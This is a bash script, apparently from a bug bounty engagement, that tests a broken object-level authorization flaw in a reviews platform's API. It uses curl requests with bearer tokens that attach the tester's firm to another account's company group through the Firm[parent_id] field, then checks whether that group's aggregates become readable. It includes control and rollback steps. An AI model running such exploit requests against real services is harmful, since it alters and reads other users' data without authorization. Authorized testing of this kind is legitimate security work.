#!/usr/bin/env bash
# step8_parent_id_bola.sh — Шаг 8: BOLA-write через Firm[parent_id]
#
# ПОЧЕМУ: в контракте кабинета (бандл main.3e3265b5.js) update() шлёт
#   Firm[parent_id]  наравне с name/address:
#     void 0!==t.parent_id && n.append("Firm[parent_id]", `${t.parent_id ?? ""}`)
# В шагах 2-3 firm/update проверялся только по name/address -> 403.
# Поле parent_id (привязка фирмы к ГРУППЕ компаний) не проверялось ни разу.
#
# ГИПОТЕЗА: сервер проверяет владельца изменяемой фирмы (id), но НЕ проверяет
# владельца parent_id -> можно привязать свою фирму к ЧУЖОЙ группе.
# Последствие: чужая группа получает моего «ребёнка» (серверный эффект на чужом
# объекте) + возможный доступ к агрегатам группы.
#
# Схема (обе фирмы МОИ: ACC1=96981, группа ACC2=97072):
#   B — baseline: ACC1 читает агрегаты чужой группы 97072  -> ожидаем 403
#   C — контроль:  своя фирма 96981 -> своя группа 96979   -> 200 = эндпоинт живой
#   R — откат контроля: parent_id=""                       -> None
#   A — атака:     своя фирма 96981 -> ЧУЖАЯ группа 97072  -> что вернёт?
#   V — проверка:  firm/list ACC1 и ACC2 (видит ли ACC2 мою фирму у себя в группе)
#   E — эскалация: ACC1 читает агрегаты группы 97072 после привязки
#   ROLLBACK: parent_id="" + проверка
# Usage: bash _tools/step8_parent_id_bola.sh
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh
H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
J1="${MR_ACC1_JWT:-}"; J2="${MR_ACC2_JWT:-}"
MY=96981          # моя отдельная фирма ACC1 (parent_id=None)
MY_GROUP=96979    # своя группа ACC1
FOREIGN_GROUP=97072  # группа ACC2 (чужой объект)
OUT="_session/_tmp/step8_parent_id.txt"; W=/tmp/mr8p; rm -rf "$W"; mkdir -p "$W"; : > "$OUT"
log(){ echo "$@" | tee -a "$OUT"; }
[ -z "$J1" ] && { echo "no acc1 jwt" >&2; exit 1; }
[ -z "$J2" ] && { echo "no acc2 jwt" >&2; exit 1; }

rollback(){
  log ""
  log "!!! АВАРИЙНЫЙ ОТКАТ $(date -Is): parent_id фирмы $MY -> пусто"
  curl -s -m 40 -H "Authorization: Bearer $J1" -H "$H_BB" \
    -F "Firm[name]=Test-user" -F "Firm[address]=Без адреса" -F "Firm[type]=5" -F "Firm[product_category]=chr" -F "Firm[parent_id]=" \
    "$API/firm/update?id=$MY" -o "$W/rb_emerg.json" -w 'http=%{http_code}\n' | tee -a "$OUT"
  curl -s -m 30 -H "Authorization: Bearer $J1" -H "$H_BB" \
    "$API/firm/list?page=1&per-page=20" -o "$W/rb_emerg_list.json"
  python3 - "$W/rb_emerg_list.json" <<'PY' 2>&1 | tee -a "$OUT"
import json, sys
d = json.load(open(sys.argv[1], encoding='utf-8', errors='replace'))
items = d if isinstance(d, list) else (d.get('data') or [])
for it in items:
    if isinstance(it, dict) and it.get('id') == 96981:
        print(f"  ROLLBACK CHECK: 96981 parent_id={it.get('parent_id')!r}")
PY
}
trap rollback EXIT

log "=== STEP8 PARENT_ID BOLA $(date -Is) ==="
log "my firm=$MY own_group=$MY_GROUP foreign_group=$FOREIGN_GROUP"

# ---------- 0. текущее состояние моей фирмы ----------
log ""
log "--- 0. baseline firm/view?id=$MY (ACC1) ---"
code=$(curl -s -m 30 -H "Authorization: Bearer $J1" -H "$H_BB" \
  "$API/firm/view?id=$MY" -o "$W/v0.json" -w '%{http_code}')
log "http=$code"
python3 - "$W/v0.json" <<'PY' 2>&1 | tee -a "$OUT"
import json, sys
d = json.load(open(sys.argv[1], encoding='utf-8', errors='replace'))
it = d if isinstance(d, dict) and 'id' in d else (d.get('data') or {})
print(f"  id={it.get('id')} name={it.get('name')!r} address={it.get('address')!r} "
      f"parent_id={it.get('parent_id')!r} isGroup={it.get('isGroup')}")
PY
sleep 3

# ---------- B. baseline: агрегаты чужой группы ----------
log ""
log "--- B. ACC1 читает агрегаты ЧУЖОЙ группы $FOREIGN_GROUP (до привязки) ---"
code=$(curl -s -m 30 -g -H "Authorization: Bearer $J1" -H "$H_BB" \
  "$API/firm/get-counts-data?id=$FOREIGN_GROUP" -o "$W/b.json" -w '%{http_code}')
log "http=$code body=$(head -c 200 "$W/b.json")"
sleep 3

# ---------- C. контроль: своя фирма -> своя группа ----------
log ""
log "--- C. КОНТРОЛЬ: firm/update?id=$MY parent_id=$MY_GROUP (своя группа) ---"
code=$(curl -s -m 40 -H "Authorization: Bearer $J1" -H "$H_BB" \
  -F "Firm[name]=Test-user" -F "Firm[address]=Без адреса" -F "Firm[type]=5" -F "Firm[product_category]=chr" -F "Firm[parent_id]=$MY_GROUP" \
  "$API/firm/update?id=$MY" -o "$W/c.json" -w '%{http_code}')
log "http=$code body=$(head -c 300 "$W/c.json")"
sleep 3

verify(){ # verify <label> <jwt> <tag>
  local label=$1 jwt=$2 tag=$3
  curl -s -m 30 -H "Authorization: Bearer $jwt" -H "$H_BB" \
    "$API/firm/list?page=1&per-page=20" -o "$W/list_$tag.json"
  python3 - "$W/list_$tag.json" "$label" <<'PY' 2>&1 | tee -a "$OUT"
import json, sys
d = json.load(open(sys.argv[1], encoding='utf-8', errors='replace'))
items = d if isinstance(d, list) else (d.get('data') or [])
print(f"  [{sys.argv[2]}]")
for it in items:
    if not isinstance(it, dict):
        continue
    print(f"    id={it.get('id')} isGroup={it.get('isGroup')} parent_id={it.get('parent_id')!r} name={it.get('name')!r}")
    for s in (it.get('firms') or []):
        if isinstance(s, dict):
            print(f"       └ child id={s.get('id')} parent_id={s.get('parent_id')!r} name={s.get('name')!r}")
PY
  sleep 2
}
log "  проверка после контроля:"
verify "ACC1 после C" "$J1" "c1"

# ---------- R. откат контроля ----------
log ""
log "--- R. откат контроля: parent_id пустой ---"
code=$(curl -s -m 40 -H "Authorization: Bearer $J1" -H "$H_BB" \
  -F "Firm[name]=Test-user" -F "Firm[address]=Без адреса" -F "Firm[type]=5" -F "Firm[product_category]=chr" -F "Firm[parent_id]=" \
  "$API/firm/update?id=$MY" -o "$W/r.json" -w '%{http_code}')
log "http=$code body=$(head -c 200 "$W/r.json")"
sleep 3
verify "ACC1 после отката" "$J1" "r1"

# ---------- A. АТАКА: своя фирма -> ЧУЖАЯ группа ----------
log ""
log "--- A. АТАКА: firm/update?id=$MY parent_id=$FOREIGN_GROUP (группа ACC2) ---"
code=$(curl -s -m 40 -H "Authorization: Bearer $J1" -H "$H_BB" \
  -F "Firm[name]=Test-user" -F "Firm[address]=Без адреса" -F "Firm[type]=5" -F "Firm[product_category]=chr" -F "Firm[parent_id]=$FOREIGN_GROUP" \
  "$API/firm/update?id=$MY" -o "$W/a.json" -w '%{http_code}')
log "http=$code body=$(head -c 300 "$W/a.json")"
sleep 3

log "  проверка после атаки:"
verify "ACC1 после A" "$J1" "a1"
verify "ACC2 после A (видит ли мою фирму в своей группе?)" "$J2" "a2"

# ---------- E. эскалация: доступ к агрегатам чужой группы ----------
log ""
log "--- E. ACC1 читает агрегаты группы $FOREIGN_GROUP ПОСЛЕ привязки ---"
code=$(curl -s -m 30 -g -H "Authorization: Bearer $J1" -H "$H_BB" \
  "$API/firm/get-counts-data?id=$FOREIGN_GROUP" -o "$W/e.json" -w '%{http_code}')
log "http=$code body=$(head -c 250 "$W/e.json")"
sleep 3

# ---------- ROLLBACK ----------
log ""
log "--- ROLLBACK: parent_id -> пусто ---"
code=$(curl -s -m 40 -H "Authorization: Bearer $J1" -H "$H_BB" \
  -F "Firm[name]=Test-user" -F "Firm[address]=Без адреса" -F "Firm[type]=5" -F "Firm[product_category]=chr" -F "Firm[parent_id]=" \
  "$API/firm/update?id=$MY" -o "$W/rb.json" -w '%{http_code}')
log "http=$code body=$(head -c 200 "$W/rb.json")"
sleep 3
verify "ACC1 финал" "$J1" "f1"
verify "ACC2 финал" "$J2" "f2"

trap - EXIT
log ""
log "=== END $(date -Is) ==="